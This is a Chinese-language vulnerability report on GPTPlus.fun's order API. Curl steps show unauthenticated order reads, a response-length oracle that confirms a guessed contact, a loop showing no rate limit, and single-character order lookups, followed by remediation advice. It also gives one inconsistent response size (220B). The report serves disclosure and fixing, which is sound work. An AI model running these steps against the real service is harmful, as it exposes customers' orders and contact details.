# GPTPlus.fun 订单读取零鉴权 + contact/adminNote 布尔差分 oracle

## 一句话

`GET /api/orders/{orderNo}/status` 无需任何凭据即返回完整订单对象。`contact` 参数虽不阻断读取，但决定响应是否附带 `adminNote` 字段：不带/带错 contact → **215B 无 adminNote**；带命中 contact → **230B，末尾多 15B 的 `,"adminNote":""`**。正负对照稳定、服务端对 contact 做 trim，构成可逐条判定任意订单持有人联系方式的布尔 oracle；且该 status 接口**零限流**（40 连发全 200、无 `ratelimit-*` 头）。另 `POST /api/orders/lookup` 仅凭单字符 contact 即返回真实订单列表（该接口约 20s 限流）。

## 前置条件

- 零账号、零 Cookie、零 Authorization。
- 一个已知 orderNo：`GP` + `YYMMDD` + 16 位十六进制（从订单页/分享链接/邮件/客服工单取得；不可顺序推）。
- 直连：`curl -sk --noproxy '*'`（走平台代理可能改写/截断响应）。

## 复现步骤

### 0) 阴性对照（证明 lookup 真查库，不是固定返回）

```bash
H=https://<target>
curl -sk --noproxy '*' -X POST "$H/api/orders/lookup" \
  -H 'Content-Type: application/json' \
  -d '{"contact":"zzq9x7_nonexist_20261111"}'
# 404 {"error":"未找到该联系方式下的订单"}

curl -sk --noproxy '*' -X POST "$H/api/orders/lookup" \
  -H 'Content-Type: application/json' -d '{"contact":""}'
# 400 {"error":"请输入有效的下单联系方式"}
```

### 1) 零凭据读单（基线形态）

```bash
O=GP26101366B00B6B024A3F2B
curl -sk --noproxy '*' "$H/api/orders/$O/status"
# 200 / 215B
# {"orderNo":"...","planName":"ChatGPT Plus","amount":158,"status":"cancelled",
#  "createdAt":"...","updatedAt":"...","expiresAt":"..."}   ← 无 adminNote
```

### 2) contact 命中 → 多出 adminNote（核心 oracle）

```bash
curl -sk --noproxy '*' "$H/api/orders/$O/status?contact=1"
# 200 / 230B，末尾追加 ,"adminNote":""          ← 命中（+15B）

curl -sk --noproxy '*' "$H/api/orders/$O/status?contact=%201%20"
# 200 / 230B                                    ← 首尾空格被 trim 后仍命中

curl -sk --noproxy '*' "$H/api/orders/$O/status?contact=%2B1"
# 200 / 215B                                    ← "+1" 不命中

curl -sk --noproxy '*' "$H/api/orders/$O/status?contact=zz_wrong_9173"
# 200 / 215B                                    ← 错误 contact 不命中
```

判读只看**同一订单**两次响应的字段集与长度差（15B），不要只看 HTTP 状态码（恒 200）。

### 3) 零限流验证

```bash
for i in $(seq 0 39); do
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
    "$H/api/orders/$O/status?contact=zz${i}q"
  sleep 0.08
done | sort | uniq -c
# 40 次全部 200，无 429；响应体恒 220B；响应头无 ratelimit-*
```

### 4) 单字符 contact 直接命中（辅助入口）

```bash
curl -sk --noproxy '*' -X POST "$H/api/orders/lookup" \
  -H 'Content-Type: application/json' -d '{"contact":"1"}'
# 200 {"items":[{"orderNo":"GP...","planName":"ChatGPT Plus","amount":158,
#      "status":"cancelled",...,"adminNote":""}]}
```

服务端未做 contact 完整格式/归属校验，短串即返回匹配到的全部订单。

### 5) 写侧对照（证明不是整站无鉴权）

```bash
curl -sk --noproxy '*' -X POST "$H/api/orders/$O/cancel" \
  -H 'Content-Type: application/json' -d '{"contact":"WRONG"}'
# 404 {"error":"未找到匹配的订单"}  ⇒ 写操作校验 contact，读路径不校验
```

## 判据

**成立**需同时满足：
1. `status` 在**不带任何参数/凭据**时返回 200 且含该 orderNo 的真实字段；
2. 同一订单在 contact 命中 vs 不命中时，`adminNote` 有无与响应长度稳定差 15B（230B vs 215B）；
3. 错误 contact、`+1`、随机串均不出现 adminNote（排除长度抖动）；
4. 40 连发无 429、无 `ratelimit-*` 头（status 零限流）；
5. 辅助：`lookup` 用明显不完整的 contact（单字符）返回 200 与真实订单列表；阴性对照 404/400。

## 影响边界（重要）

- 响应字段固定为 `orderNo/planName/amount/status/createdAt/updatedAt/expiresAt(+adminNote)`；未支付单不带 `cardCode`，故本项是**订单隐私 + 联系方式 oracle**，不等价于兑换凭证 CDK 泄露。
- oracle 需要已知 orderNo；每次只能判定一个候选 contact 是否命中，不能直接读出完整联系方式。
- `lookup` 有频控（约 20s 恢复）；`status` 虽实测零限流，仍应遵守授权节奏、勿压测。

## 失败时的常见原因

1. **orderNo 格式错**：`GP` + `YYMMDD` + 16 位十六进制；不要用页面展示片段。
2. **用 POST 打 status**：这是 GET 接口，405 不代表不存在。
3. **只看状态码不看字段/长度**：会把 oracle 漏判成普通 200。
4. **contact 未 URL 编码或带空格/加号**：可能不命中；按需 `%20`/`%2B`。
5. **被 lookup 的 429 误导**：lookup 限流不等于 status 限流，换 status 单发读取。
6. **走代理**：响应可能被改写/截断，必须 `--noproxy '*'`。

## 修复建议

读接口同样要求 contact/token 双因素或会话归属校验；不要用字段存在性做隐式确认；lookup 强制 contact 完整格式并限速；对已支付订单的 cardCode 单独鉴权。